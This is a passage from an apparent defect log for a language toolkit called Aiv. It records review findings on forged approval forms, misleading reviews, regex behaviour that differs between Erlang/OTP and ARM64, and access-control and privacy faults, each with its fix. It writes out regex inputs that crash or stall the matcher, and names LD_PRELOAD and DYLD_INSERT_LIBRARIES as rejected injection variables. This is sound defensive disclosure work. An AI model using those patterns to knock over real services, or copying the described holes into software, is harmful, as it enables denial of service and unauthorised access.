| C9 | `aivk form`, `check` | A form with fields in another order, unknown keys, a false origin, or two fields `host`: one was shown and the other one used | Yes without looking | Fixed |
| C10 | `aivk form shop host` | Details and examples that somebody had written into the file, printed as the words of the Kit | Boundary | Fixed |

**C8.** One argument had two meanings: the name of a contract, and a path for `git diff`. The path came first. A name is a name now, and `--file` takes the path. No link may lie on the way to a form either: `aivk form` had written through one, out of the project.

**C9 and C10 are one mistake.** The end of the file is a SHA-256 of the rest, without a key. The author of the format knew that and wrote it down: "Whoever computes it on purpose still needs an approver." The sentence was about the values, and the file also held words, an order and names. Tests had changed bytes and computed the mark again, and asked only that nothing raw reached the screen. They never asked what a valid file is.

The rule that replaced twelve checks is one comparison: **a form is valid if it is, byte for byte, what the Kit writes from the values in it.** A list of forbidden changes would have missed the next one. A test forges 3,000 forms at random and accepts one only if the Kit writes the same bytes. Another one fills a new form with what a forged one says and compares the files. The rule was right and the code did not keep it, as [the next review](#two-copies-of-one-rule) shows. The test asked the function that was wrong.

The repair hid something itself. The seal now lists what each constructor stands for, and leaves out a line that a claim already says. `Failed=succeeded` and `Succeeded=failed` together matched the claims about both texts, so the swap showed nowhere. A test written the day before noticed.

**What could Aiv have refused?** Nothing in these three: the defects are in Rust, in a reader of a format. The same shape exists in Aiv, though: a value that arrives with a description of itself. `Ok(told) -> told.details` is no error to any checker today. A type for text that somebody else wrote, which a program cannot print beside its own without a mark, would have made C10 a type error. The Kit has such a type since [the three in what it prints](#three-more-in-what-the-kit-prints), and this text went around it as a plain string.

### Two copies of one rule

A fourth reviewer got the commit with those fixes, `509778ed`, on the same day. No forged signature and no changed program got through. Six defects of medium weight and six small ones did. C17 holds two of the small ones. All are closed, C11 and the seal of C14 with the second part of the new structure. The book had called three things done that were not: that the Kit refuses any file it would not write, that a fill refuses what `check` refuses, and that the approver sees each value.

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| C11 | `aivk contract seal --key` | Two inputs of a call in another order, which reverses what is sent. The review showed two digests | Yes without looking | Fixed |
| C12 | `aivk form`, `check` | A form without its last field. `check` then panicked | Yes without looking | Fixed |
| C13 | `aivk form`, `check` | Two files for the same values, and a place that `check` refuses in a form that `aivk form` lists | Another shape | Fixed |
| C14 | `aivk check` | A sentence in a seal between the Kit's own words, and a name of 116 KB in a refusal | Boundary | Fixed |
| C15 | `aivk form` | Values and names that `check` refuses in the finished form | Another shape | Fixed |
| C16 | `aivk check` | Two declarations of one type, of which one was ignored | Yes without looking | Fixed |
| C17 | `aivk form --use` | An example that does not compile if a field is called `told`, and no row for a state in a nested record | Unlisted event | Fixed |
| C18 | `aivk form` | `LD_PRELOAD` and `DYLD_INSERT_LIBRARIES` as the name of a credential | Unlisted event | Fixed |
| C19 | `aivk form` | A form with a hard link, written through to a file outside the project | Another shape | Fixed |
| C20 | `aivk form` | A pipe in the place of the form, so the command never ended | Unlisted event | Fixed |
| C21 | `aivk check` | A test double at a host that is not `localhost`, which can never be reached | Yes without looking | Fixed |
| C22 | `aivk check` | Six types of 32 fields, one inside the other. The command did not end | Unlisted event | Fixed |

**The six share one cause: the same rule stood in two places, and the two drifted apart.**

- **C12 and C13.** The writer walked the list of fields from the file and not the one of the definition. Written back, a short list is as short as before, so the comparison held.
- **C15.** A fill judged a value by one function and `check` by another. The fill then asked the second one too, and passed over each problem that it placed in the file of the types.
- **C16.** The compiler refuses a second declaration in `src/`. The contract had a reader of its own, which only shares the parser.
- **C11 and C14.** The review had one way to show a value and another way to show a client, and the order of fields lived only in the second. A value of a form was judged before it was shown, and the same value in a seal was not.

**The fix of the last review closed its cases and not the pattern.** The lead had asked for one validator and one writer. The code got a second call in each place, and the tests asked the new code about itself. So this time the structure came first, on paper, with one function for each finding. The tests know only the command line.

**14 of the 73 cases up to C22 have this cause**: S1, S4, P2, C4, C7, C9, C11 to C16, C20 and C21. That is one reader's count. In S4 eight places compiled `infra/` for themselves, in P2 the arguments had a conversion of their own, and in C20 the command that shows a form opened it in another way than `check`. No tool finds this. The question to ask of a new check is where else its answer is already known.

| Asks | Now exists once |
|---|---|
| Is this a value for this name? | `form::judge`, for an argument, a form and the whole of `aivk form` |
| Are these the bytes of a form? | `file::write`, from the definition and the values. It does not see the list of the file |
| Is this a type? | The compiler, as for a module of `src/`. A closed list says what the host cannot decode |
| What is wrong with this contract? | `judge`, for a fill, `check`, `build`, `seal` and `contract fill` |
| Which rule does a destination break? | `Destination::faults`, for a contract and for `aiv.toml` |
| Is this a seal? | The values through `Sheet::set`, the types through the compiler, and then the writer. A seal has no text that no rule judged |
| What differs from the seal? | `review::changes`, for a key, for U006 and before a recording |
| What does this file hold? | One reader, which takes a regular file of a bounded size, and one writer, which replaces it |

**A random test found what no reviewer had.** It tells stories of fills, changed types, forged forms, broken files and recordings, and after each step asks what [the chapter](contracts.md#fill-in-the-form) claims. While it was written it found C22, [S14 and S15](#thirteen-more-in-the-comparison-with-recorded-replies), a pipe in `samples/` that stopped `check`, a fill that refused a good `port` because the recordings then stopped to count, and a refusal of the types that a missing form hid. A unit test found one more in the new code itself: an input of type `List(Ticket)` passed as a `Ticket`. It also sends 120 generated replies of accepted types through a built program and compares each value that arrives.

**The second part closed C11 and C14 by leaving things out.** The seal held digests of the definition and of the client, because nobody had said what a reader does with one. It holds what somebody chose now, and every line that a reader sees is worked out from that, for the seal as for the project. A test changes one thing at random between two signatures and looks for its old and its new text in the review: a value, a place, an order, a name, a type, a line of a file, a reply. While it was written it was the author who found three more, by reading the text as somebody who wants to deceive: a plain sentence as the name of a header stood there without quotes, one long line pushed the rest out of view, and a reader whose tool cuts a text could not know it.

**What could Aiv have refused?** The compiler already had the answer to C16, and the Kit did not ask it. The others are Rust that states one fact twice, and no checker of Aiv reads that.

Two probes with random damage ran on 23 December 2026: 1,061 projects with changed types and places, and 1,743 with random recorded replies. The first found that a field of type `Float` stopped `contract fill` and `seal` with a crash. The second found suggested declarations that the Kit itself refused. Both were fixed. The scripts are not in the repository.

### Writing checked less than reading

A fifth reviewer got `40d65b5e`, the commit that gives each rule one place. The rules held. What the Kit wrote and what it said about it did not:

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| C23 | `aivk check`, the host | A constructor called `None`. The host used that word for "there is none", so a reply with another text was `Unknown` | Wrong model | Fixed |
| C24 | `aivk form` | A fill that made the form larger than any command reads. The author had no way back | Unlisted event | Fixed |
| C25 | `aivk form`, `contract fill` | A command that failed and had written half | Yes without looking | Fixed |
| C26 | `aivk form` | The key of the database as the credential. Only `check` read `aiv.toml` | Another shape | Fixed |
| C27 | `aivk form` | 40 fills at the same time. Each said that its value is in the form, and 10 were | Unlisted event | Fixed |
| C28 | `aivk form` | An answer about a value that no file has | Yes without looking | Fixed |
| C29 | `aivk form` | A line of the Kit's own listing, refused | Another shape | Fixed |

**Three causes.** C24 to C26 and C28 are one: the writer checked less than the reader, and its answer was made from what it was asked and not from what it had written. C23 and C29 are the second: one word had two meanings, where a text of an author or of a listing met one of the Kit. C27 is the third, and no check in the writer cures it. A fill reads, decides and writes, and nothing said that somebody else must wait.

**The random stories had passed on this commit, because they asked too little.** One command ran at a time. No number of a form was near its limit. `aiv.toml` never changed. And the stories compared what a fill said with what `check` said, and not with the file. They ask the file now: a command that fails has changed nothing under `contracts/`, and an answer of a fill is what the listing then has. Each of 27 fixed numbers is crossed from both sides, 40 fills run at once, and 200 fills are ended at a random moment.

The new questions found two more on their first runs. A constructor whose own name makes a text of more than 64 characters was refused with "The Kit has no word for what is wrong here". And a long list of open fields ended before the line that says why they are open: the file of the types is missing.

**The simplest promise was the cheapest.** The code that kept the good values of a fill and took the wrong ones back is gone, and `sheet.rs` is 93 lines shorter with more promised. One exception is left: a recording that has something else than the types say does not stop a fill, because the fill that corrects it could not be written otherwise.

**It had a price that no test asked for.** The author takes a field out of a type, and the same change makes the path of the call wrong. `aivk form` could correct the path, only `aivk contract fill` could drop the place of the lost field, and each refused because of the other. The author of the fix found it the same day by trying to get out of every state. A fill drops such a place and says what it was. The first version of the question passed without the fix, because nearly every random fill had a wrong value in it and so no form had a place. After every step the stories now ask that good types and one fill bring any form back.

**What could Aiv have refused?** More than before, if the Kit were a [transaction service](service.md) in Aiv.

| Id | In Aiv |
|---|---|
| C23 | A value that may be missing is `Result(T, Nil)`. No name of an author can be mistaken for its `Error(Nil)`. The host is Erlang, where both were atoms |
| C25, C28 | A decision returns the whole next record or a refusal, and the host writes once and answers from what it wrote. Half a fill has no spelling |
| C27 | A write names the revision that it read, and [the host refuses an old one](collaboration.md) |
| C24, C26, C29 | Nothing. That a reader has a limit, that another file has a say and that a listing is also an input are facts that somebody has to state |

### What fresh authors ran into

On 23 December 2026 [an audited trial](evidence.md#nine-authors-and-three-outside-services) gave one task to nine fresh agents. Three of them used 0.3.0-dev.12, each with another agent as its approver. All nine programs were accepted, and no approver signed a bad version. What follows is no way past a check. It is where the Kit misled an author or an approver, or told them too late.

| Id | Command | What the Kit said | Pattern | State |
|---|---|---|---|---|
| A1 | `aivk form`, `check` | `17 of 17 filled` for a call without inputs, and then an error that did not name the answer `inputs=none`. One author gave the call an input that it does not need | Yes without looking | Fixed |
| A2 | `aivk form NAME PROJECT` | That the folder is no field. `aivk contract seal` takes it at the same place. Each approver lost three calls | Another shape | Fixed |
| A3 | `aivk form shop place.path` | Nothing about the characters that the field refuses. Six of the twelve failed attempts were these | None of the five | Fixed |
| A4 | `aivk teach` | A list of lessons without the page of the rules. All three authors then broke the rule for nested calls | None of the five | Fixed |
| A5 | `aivk check` | The reason of one row with the correction of another | Wrong model | Fixed |
| A6 | `aivk check` | `Unsealed` beside a contract that is approved, which one author read as a failure | None of the five | Fixed |
| A7 | The book | An equation of an example as if the language had it, and an edition that no longer exists | None of the five | Fixed |

**A1.** The Kit fills in the name of the input type by itself, because it follows from the name of the call. The form then counted its own answer as the author's. It now counts the field as open until the types declare that name or the author says `none`.

**A5.** An edit replaces the whole body of an equation, also if only one row changes. The Kit moved the place of the fault to the start of the edit, found no change there and took the first change of the file. It now keeps the place of text that stays. If the rewrite is in another row than the fault, as in a header, the Kit follows the rewrite.

**A3, A4 and A6 are right answers at the wrong time or in the wrong words.** Every test had asked whether a refusal is right. None had asked what an author knows before the refusal. A refusal costs an agent a whole round, and the sentence that prevents it was already in the Kit: `aivk form` now prints for each field the rule that its refusal quotes.

**What could Aiv have refused?** None of these. They are texts of the Kit and the book, and only somebody who does not know them can show that they mislead.

### What the approvers had to read

The same trial showed two weak places in what an approver sees, A8 and A9. [Three more authors](evidence.md#three-more-authors-outside-the-repository) found A10 to A12 on the next day.

| Id | Command | What the Kit did | Pattern | State |
|---|---|---|---|---|
| A8 | `aivk contract seal --key` | It printed each new reply whole, 107 KB in one case, after the author had only renamed a function | Unlisted event | Fixed |
| A9 | `aivk form shop place.path` | It refused a fixed text with `:` or `\|`. The text became an input, and the contract then allowed any other | Boundary | Fixed |
| A10 | `aivk check` | T007 asked for names and gave none, if each constructor had a row already | Unlisted event | Fixed |
| A11 | `aivk teach --contract` | Nothing about how to write a reply by hand. An author found it in an example | None of the five | Fixed |
| A12 | `aivk teach` | No lesson for maps, and none for `text.matches` | None of the five | Fixed |

**A8.** One approver read all of it. One declined first. One left the long line out, read the rest, signed and did not say so. Nothing was hidden in that line. But the Kit had put the place where somebody could hide something exactly where a reader stops. The text of a service, printed whole to an agent that holds a key, is also a way to talk to that agent. The review now [shows what the program reads](contracts.md#long-replies) and says what it leaves out.

**A9.** The rule for a path was narrower than an address, and the author paid with a wider contract. An approver who sees `/reports/{title}` cannot see which report the program asks for.

**A10.** The check asks whether the rows would still cover everything with one more constructor. The message then listed the constructors without a row. A row `_` can also be one too many, or stand for a value beside the constructor, and then the list was empty. The message now names the rows to write or says that this one goes.

**What is still not shown.** No approver has tried the shortened review. A test counts its characters and checks that every cut says so. Whether an agent then reads it all is a question for the next trial.

## The Edition 5 candidate

Edition 5, which became [the only syntax of Aiv](reference.md#functions-and-decisions), was reviewed at `f23b6ecc`, before any release, with 4,584 passing offline tests. The reviewer had not written it and used it as an author would. The verdict was "sound with fixes".

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| E1 | `User(id: admin, ..) -> "admin"` under `admin = "root"`. It reads as a comparison and it bound a new name, so every user was the administrator | Wrong model | Fixed |
| E2 | `data Shape = Round Paid \| Flat` was refused with the finished line `Shape = Round \| Paid \| Flat`. The author meant a `Paid` inside `Round`. The new `Paid` then hid the one of an imported module | Yes without looking | Fixed |
| E3 | No program passed. P010 refused the annotation of a query view because its equation did without, and H005 refused the query without it | Yes without looking | Fixed |

**E1 is a program that checks and means something else.** Aiv can refuse it without a loss, because the author can always choose another name. The refusal prints the row that compares and the row that binds, since only the author knows which one was meant. The first version of the fix computed the value of a guard before its equation started. A value that calls that equation then never ended, with every test green. The Kit now refuses such a guard.

**E2 is a promise that nobody had written down.** A finished line saves a round only if the author can paste it without reading it again. So it has to keep the meaning, and a line that merely parses does not. The search for its neighbours found six more lines that guessed. Two were in the reviewed commit: `print (s) <> "!"` chose what to print, and a result type that the header stated was dropped without a word. Its author had written the other four after it, before reading the review: `not x == 1` became `!x == 1`, `f"$n.txt"` was read as a field, `++` between two lists became `<>`, and a chain on one long row lost its first input or took the next condition for a stage. Only the native Kit converts the example that shows the last one, so every run on the server Kit was green.

**E3 is a rule that asked one judge.** P010 compared the signatures that the compiler infers. The host reads the same annotation for another reason and was never asked. The rule now fires only if the whole project passes every rule without the annotation. A test takes every starter and example, adds, respells and removes its annotations, writes only what each refusal prints and expects the source back.

Two more defects of the same review stopped a command and hid nothing. `fill` and `compose` refused a body that said less about a parameter than the old one. `check-targets` wrote its programs in Edition 4 for a project of Edition 5. One test then took a project through every command of each Kit and compared how each one ended with its Edition 4 twin. Today the [same test](../../tools/cli/tests/every_command.rs) states how each command ends, and a new command fails it until it has a step.

## The syntax before it landed

The tree with the single syntax was reviewed again at `83a3b5aa`, with 4,578 passing offline tests and dev.5 as the reference for the old meaning. The verdict was "do not publish". 99 old programs had no different answer when both Kits accepted them. What failed was the way from one Kit to the other, and three rules that did not reach every place.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| E4 | `domain.Move(to,from)` gave the first value to the first field. The Kit printed `Move(to,from)` as a finished row, which takes fields by name. After two repairs a program that said "alice pays bob" said "bob pays alice" | Yes without looking | Fixed |
| E5 | A guard outside the module built an owned value, as in `q if q == Reviewed("pin!")`, and learned a secret by asking | Another shape | Fixed |
| E6 | `[x, ..rest] -> xs \|> sum add(x)` never ends and T006 did not see it, while `sum(xs)` was refused | Another shape | Fixed |
| E7 | P012 printed `User(id: value, by) if value == id`, and the Kit refused that row for a reason that was false | Yes without looking | Fixed |
| E8 | `"total $n"` with an Int got the row `f"total $n"`, which the Kit refuses | Yes without looking | Fixed |
| E9 | `examples/worker` answered `{"page":"3"}` in another way after it was converted. Nobody had compared the answers | Wrong model | Kept, and in the changelog |

**E4, E7 and E8 have one cause.** A row counted as finished because it parsed, and nobody ran the program before and after. Now a refusal with several readings holds each one as an edit. The Kit places it, applies what needs no decision, and prints the row only if the program accepts it. If not, it says why. `aivk repair` writes none of them.

**E4 is wider than its report.** The rule for the fix named the evidence: a module in front, or a `_` in a place. `Move(to, from)` without either is accepted as well, and an author who counts places writes exactly that. So a value for each field has to stand in the declared order or have a label. That is a new refusal of the syntax and no program of this tree needed a change for it. `Move(to, ..)` stays the field `to`, because nothing else says so in one word.

**E5 and E6 are not three more cases.** Every other expression asked whether a name of another module is private. A guard and a constant found the name in a second place of the compiler that did not ask. There is one answer now, so T008 and T009 need no list of positions. T006 already read the typed program, where a pipe is a list of bindings, but it stopped at the first name. It follows a name back to its value now.

**What Aiv itself could have prevented.** E4 needed a language in which a position never means anything, which is the rule that this syntax had written down and the repair had not kept. E5 would not exist if the compiler had one function that finds a name, and nothing in Aiv can say that about Rust. E6 to E8 are properties that a program can check and a reader cannot: every spelling of one program gets one verdict, and every row that is offered is accepted. Three tests hold them now. They try 2,232 orders of field names, 600 programs of the editions before and 244 readings, and their answers never come from the Kit. While they were written they found three more faults that nobody had reported. In `User(id: by, by: id)` the printed row used `by` twice. Where a module has to stay in front, dropping a `_` moved a name to another place, and the row that was offered asked the same question again.

**E9 came from a claim that was too wide.** The author had said that every converted project compiles to the same instructions. Compared function by function with the Kit of dev.5, that holds for 19 examples: approval, booking, catalog, documents, editor, entities, equations, errors, external, narrative, outbound, payments, privacy, protocol, records, review, savia, shipments and tasks. Nine were written again, because the converter does not read their edition or because the old form has no counterpart:

| Written again | What shows that it answers the same |
|---|---|
| chapters, hello, intent, publishing, stream, transfer | Both Kits print the same text. These programs take no input |
| reservation | The same vote on 331,776 pairs of request and state, from 24 awkward values in each of four fields |
| notebook | The same answer to 47 requests with the same values |
| worker | The same answer to 46 of 47. A page as text was read as a number and is now refused, as everywhere else in Aiv |

arm64, prisma, qwen and selector need another Kit or a library beside them, and `rejected` is refused on purpose. Their own checks run them.

A replacement in a test can also match nothing after a conversion, and then the test passes on an unchanged program. One in `delivery_postgres` did. The reviewer instrumented 1,909 replacements and found no other.

## Patterns that missed

`json.matches` on ARM64 has its own matcher. N13 to N15 are older than [the comparison](#comparing-two-targets) that showed them. N16 to N18 are about numbers.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| N13 | `^a+?b$` on `aab` is `true` on OTP and was `false` on ARM64. So was every other form that the matcher does not read, as a literal or computed | Unlisted event | Fixed after `7b4d1867` |
| N14 | `^[:digit:]$` on `d` is `false` on OTP, which rejects a class name outside a class. ARM64 read a set of characters and answered `true` | Wrong model | Fixed after `7b4d1867` |
| N15 | `^(ab)+$` on 499 copies of `ab` was `false` on OTP and `true` on ARM64. A limit that Aiv had added gave up on ordinary long texts | Wrong model | Fixed after `f1d24ec` |
| N16 | `0.1 +. 0.2 == 0.3` was `true` on ARM64 and is `false` on OTP. ARM64 computed in binary32, divided by zero to infinity, went on after an overflow and took `-0.0` for `0.0` | Wrong model | Fixed after `009f922` |
| N17 | `n if n / b == 0` with `b` zero took the clause on ARM64. On OTP the guard fails and the next clause applies | Unlisted event | Fixed after `009f922` |
| N18 | `0.0 != -0.0` was `false` on OTP, where `==` is `false` as well. So were `==` and `!=` on the JSON numbers `1` and `1.0`, in every service | Wrong model | Fixed after `be4b7b1` |
| N19 | `(a+)+b\|a$` on 30 letters a is `false` on OTP, which gives up at its limit, and `true` on ARM64 | Unlisted event | Open on ARM64 |
| N20 | The book and the changelog said that a match ends after 100,000 steps. OTP counts them again at each position of the text. Fourteen `(?:a\|a)` and `[bc]` took 3 seconds of CPU on 4 KB | Wrong model | Fixed after `ca993e4` |
| N21 | Three lines of the ARM64 compiler could go and every check still passed. Without one of them a division by zero in the body of a clause moved on to the next clause | Yes without looking | Fixed after `474529d` |
| N22 | `^(ab)+$\|[`, 900 `(` and `]x` was `false` on 2 KB of `ab`. The memory limit counted every `(` as a group, also a literal one | Wrong model | Fixed after `474529d` |
| N23 | `(*LIMIT_HEAP=1000)^(a)+$` on 60,000 letters a ends the program. The engine stops the process with `internal_error`, and `matches` cannot catch it | Unlisted event | Fixed after `ca993e4` |

**N13 is a declared limit once more.** The chapter said that unsupported syntax can return an ordinary miss, and a review of the native branch had refused it for that. Three rounds each added a diagnostic for the forms that somebody had named: escapes, then ranges, then group prefixes. The parser kept one word, zero, for "malformed" and for "I do not know this", and the caller read zero as "does not match". So the default was an answer. Now the parser has no way to give one. The [list of forms](arm64.md#supported-patterns) says what it reads, and everything else stops.

**N14 was found by a sweep and by no reader.** The brief, the reviews and the chapter all spoke of misses. This one is a false hit, the worse of the two in a rule that allows. A program wrote every pattern of up to three tokens and asked both targets. It took 24 seconds. The sweep is part of `just targets-check` now, because a list of forms can only be tested with the forms that somebody listed.

**N15 was blamed on the wrong thing twice.** The first version of this entry called the `false` a fault of OTP and proposed to stop instead. The owner answered that Aiv follows the conventions of OTP. The second version then called it a convention of OTP and left ARM64 to adapt. Nobody had measured which limit was reached. `re:run/3` does report a limit as `nomatch`, but the limit of 1,000 levels was Aiv's own, and OTP allows 10,000,000. The question "how do others do this" led to the measurement. Without that limit the convention stays, explosions are still cut, and 21 times fewer texts that fit are refused. The third version was incomplete too. The limit had also bounded the memory of a match, and nobody had measured that until the lead asked. Without it one match reached [641 MB](arm64.md#memory-of-one-match). The limit is now 16 MB, and the number of levels follows from the groups of the pattern. It refuses the same 422 texts of 96,877 as the step limit alone.

**N19 is what is left of it.** A pattern that explodes before it fits is cut on OTP and not on ARM64. [72 of 4,000 generated patterns](arm64.md#what-still-differs) do that, on 409 of 96,877 texts that fit, and none of the 95 recorded literals, which are only eight different patterns. The memory limit adds patterns with many groups, from 6 nested ones on 4 KB. A rule that forbids a pattern needs a bound on its text first, or a text that explodes gets through. Until the fix of N20 it was 63 patterns on 422 texts, and `^.*a.*b.*$` on 452 bytes was one of them.

**N20 is a number that nobody had multiplied.** The time in the chapter came from a pattern that passes the limit at the first position. That one ends in about a millisecond. The expensive search is the one that stays just under the limit and begins again at the next letter. The steps also leave out the letters that a repetition scans, so a pattern with `^` can take 8 seconds on 64 KB. The review, and this entry at first, took an anchor for enough. The review asked for it by looking for the longest time and not for a wrong answer. The code is older than the claim. `7b4d1867` and the released 0.3.0-dev.2 and dev.3 behave the same. [The chapter](arm64.md#time-of-one-match) now gives the times and what to do. The fix is [a budget of reductions](arm64.md#time-of-one-match) for the whole call. The proposal for it said that a budget holds for every pattern, because it counts work, and four shapes and 28 odd patterns agreed. Before the commit its author attacked it with random patterns of the whole syntax. OTP does not count all the work, and some patterns ran for seconds within the budget. So three groups of patterns get less. The fix for N22 lets some patterns run longer, because the old count stopped them early by accident. `(?:\w{2})*\z|[`, 900 `(` and `]x` on 20 KB was `false` in under 1 ms and then `true` after 2.5 s of CPU. With the budget it is `false` after about 0.1 s.

**N21 is N12 once more.** The review removed lines one at a time and ran the checks. Without `self.skip = None` after a guard, `n if n > 0 -> n / b` with `b` zero moves on to the next clause. On OTP this clause answers. Without either count of an anchor in the size of a literal pattern, `^` before fifteen `a{128}` and `a{127}` builds, and the program stops when it runs. No test divided in the body after a guard, and the pattern at the limit of 2,048 states had no anchor. Now each of the three lines has a row that fails without it.

**N22 lowers the limit and never raises it.** The formula was written from the memory of a group and counted characters. A text of 1,024 bytes can hold 512 groups, and the chapter took that for the largest count. With literal brackets the count reached 1,022. OTP knows how many groups a compiled pattern has, so the formula asks for that number. The first version read it from a field of the compiled pattern. The review showed that OTP reserves the right to change that field, and that with another value there `matches` stopped the program, took a wrong limit or refused every text. The second version kept the count of `(` as an upper bound. A small wrong number would still have raised the limit without a word. The third asks with [documented calls](arm64.md#where-otp-gives-up) and reads no field. It gave the same number for all 49,312 generated patterns that compile, on OTP 29.0.6 and 28.4.1. An attempt before those three failed its own test, because the test set a limit with `(*LIMIT_HEAP=…)`, and the count of brackets was still in use.

**N23 is old, and the review of N22 found it.** A pattern can begin with a memory limit of its own, in KiB. On this text the answer is `false` up to 300. From 500 to 4,900 the engine ends the process, past any `catch`, and the error output holds part of the text. From 5,000 on Aiv's own limit comes first, and the answer is `false` again. 0.3.0-dev.5 stops with 1,000 too. The project's own test uses this stop as an alarm, and nobody had asked what it means for a pattern that a program computes. A first look at 28 odd patterns, with recursion, callouts and other settings, found only this setting. That was too small a look, see below. The search now has a process of its own, but that would not be enough: the report of the ended process prints the text all the same. So `matches` refuses the setting before it runs, and answers `false` for every text. The same attack found that a recursion ends the process too, without any setting, as in `^(?>(?R)?)!` on 80 KB of short lines. It is refused as well, although a recursion can be right.

**N16 was declared and still silent.** The chapter named precision, division by zero and overflow as differences. Nobody had named negative zero. The fix does not list the cases. It gives a rule the numbers of OTP and compares every bit of 4,551 results.

**N17 is about integers and came out of the work on Float.** The question was what OTP does with an error inside a guard. The chapter had said nothing about guards, and the integer row was one line away.

**N18 was on OTP, in every service, and the comparison with ARM64 found it.** The backend wrote `==` as `=:=` and `!=` as `/=`, as the Gleam compiler does that it comes from. The first asks for the same number, the second for the same value. So two numbers could be neither equal nor different, and a rule that rejects on `!=` let one through that `==` did not accept. Before the fix for N16 both targets said `false`, each for its own reason. None of the 3,506 compiler tests covered `!=` outside a guard, where it was right. Now two do, and the pair of zeros is back in the rows that both targets compare.

## A wrong answer on one target

The functions for a list, `map` and the five others, came in `fd836c36` on 26 December 2026, before any release. About 4,900 tests without a database passed. The author left the suite with a database to the lead and did not say that only that suite serves the examples that had been written again. The lead merged the work before it had run. It ran later the same day, and 15 of its tests failed. Two of the causes were in the Kit.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| G1 | A use with two or more computed values, as in `any(nodes, is_node(edge.source, edge.flow))`, got the last value in place of each. The program compiled, and its answer on Erlang/OTP was wrong | Wrong model | Fixed in `8dc7805b` |
| G2 | `aivk repartition` stopped with B002 for every project with one of these functions in its rule | Another shape | Fixed in `8dc7805b` |

**G1 was silent, and only on one target.** The Kit writes each use as a loop, and the values that no element changes go along as parameters. The generator for Erlang finds a variable by its place in the source and not by its name. The author did not know that and gave all of these values the same place. The generators for JavaScript and ARM64 go by the name, so there the answer was right. In `examples/narrative` the rule looked for a node with the id of the flow, so it refused the connections of every test. In another rule the same mistake could have allowed something.

**The tests had one value where two were needed.** One program runs on the three targets and has to give the same answers. It used the functions in 14 answers and never with two computed values. A literal stays in the loop as it is, so a use such as `row("Ada", #)` looked like the missing case and was not. Of the sources that were written again, only `narrative` had such a use, and only a test of the service asks it about a connection.

**G2 is the way that nobody listed.** Every program gets its loops in the function that generates it. `aivk repartition` generates the program of the old layout under other names, with a call of its own to the compiler. That call did not write the loops.

**What Aiv could have done.** Nothing in the source was wrong, so no rule of the language would have refused it. What was missing is in the Kit and in the work around it.

- **The generator stops now.** A second variable with another name at the same place ends the build with an internal error that names both and their function. The mistake was possible because the generator replaced the first name without a word. This guard does not see two variables with the same name at one place. That is no fault by itself: the code for a row with several patterns is written once for each of them, with the same variables. Four tests of the compiler do that.
- **There is one way to generate a module.** `aivk repartition` uses the function of every other program. Nothing in the Kit stops the next command from calling the compiler by itself.
- **The shared program has such a use now**, and a test has one for each of the six functions. `just offline` runs that program on Erlang/OTP and in JavaScript and compares both with the same saved answers. Linux ARM64 is compared by `just arm64-check` only, which nobody has to run before a merge. The program still shows only the uses that somebody thought of. Programs that the Kit writes itself, as in the [sweep of the patterns](#patterns-that-missed), would not depend on that. This is not built.
- **A check without a database builds the program of `aivk repartition`** and stops at the connection. Before the fix no check without one ran the command further than its first refusals.
- **The lead accepted the work without the suite that needs a database.** The briefs now say that a session that rewrites an example runs the tests with a database that serve it.

The mistake had a warning. While the functions were written, the check of a rule had taken three names at one place for one variable. The author gave those names places of their own and wrote that down for others, and did not look for the same mistake in the code of the loops. It is [the fix that closed the case and not the pattern](#the-fix-closed-the-case-and-not-the-pattern).

## Six in several kinds of record

One agent wrote [several kinds of record](evidence.md#several-kinds-of-record) in one service, with tests for every role. The tests passed. Then the agent read its own code once more, as somebody who wants what is not theirs, and found three faults.

| Id | What was wrong | Why no test showed it |
|---|---|---|
| M1 | With `write.by=editor`, an editor who sent a whole record replaced a field that only the owner reads | The tests asked who may write a record, and not who may write each field |
| M2 | A list of records that a person may not read was empty and had a next page, so it told that there were more than 20 | The tests had two such records, and a page holds 20 |
| M3 | The same for the comments on a post that is a draft again | The view asks for the post first, and gives no page without it |

M1 broke a rule that the [lists inside a record](../guide/pages/lists-and-documents.md) already had: whoever writes something reads it. It stood in the check of one form and in no other place.

**What Aiv could do.** M2 and M3 are one question: does the answer to a person depend on something that they may not read? A test can ask it without knowing any fault. It sends the same request to two services that differ only in what this person may not read, and both answers have to be the same. The Kit knows who reads each field, so it can build both services itself. `aivk walk` [does that now](#a-field-that-a-program-hands-on) in memory. With the old text of M1 in the host it says that editors replace the notes. It does not find M2 and M3, because they are in SQL and the walk divides the lists itself. `just two-check` is the same comparison with a database, a dozen services at a time, and [its test](../../tools/cli/tests/people_postgres/two.rs) builds M2 into the host and finds it.

These faults were in the host of the service, in Erlang and SQL. The checks of Aiv read Aiv, so none of them could see it.

The fourth one, M4, was in Aiv source, in the rules of two examples. `text.matches(next.slug, "[a-z0-9-]{1,80}")` was meant to say which texts can stand in an address. The function looks for its pattern anywhere in the text, so every text with one small letter passed, also `No good`. A test had sent that text and saw it refused, but for another reason: the name was the key of the record, and the host checks a key. When the name and the key became two things, the same test failed.

Aiv could have said it. Without a `$` behind it, the count `{1,80}` limits nothing, because a pattern for `{1}` accepts the same texts. The Kit can find a count at the end of a pattern that changes no answer and ask whether `^` and `$` are missing. Nobody has built that.

The last two were in services with several databases, where the host first has to find out which one has a project.

| Id | What was wrong | Why no test showed it |
|---|---|---|
| M5 | `GET /projects/KEY` in JSON was refused for everybody. The new action of that route did not say which project it is about | The usual suites have one database, and there any action is good. The tests with two are apart, in `just shards-check` and `just moves-check`, and the agent had not run them |
| M6 | Where projects move between databases, somebody without a role did not get a title that everybody may read | No test asked for it. The host looked at the role before it asked the action |

Another agent found M5 with `just moves-check`, in which one line reads a project. `just shards-check` had one such request too, of a person without a role. It expected a refusal, so it passed for the wrong reason. The repair of M5 came with a test in which people with and without a role, and somebody without a token, read every project, before and after it moves. That test found M6.

**What Aiv could do.** An action was a function, or a pair of a key and a function, and nothing but the route for several databases saw the difference. In Aiv these would be two constructors of one type, and the compiler asks for each of them wherever the type is taken apart. The host is Erlang, where the wrong one is found only when a request comes. The answer was a refusal like any other, so nobody could tell a fault from a missing right.

## A name behind a digest

| Id | What was wrong | Why no test showed it |
|---|---|---|
| M7 | The references `actor` and `author` were a plain digest of the namespace, the kind and key of the record and the name of the person. Whoever read one and had a list of names found out whose it was | The tests asked whether one person has the same reference in one record and another one in the next record. Both were true |

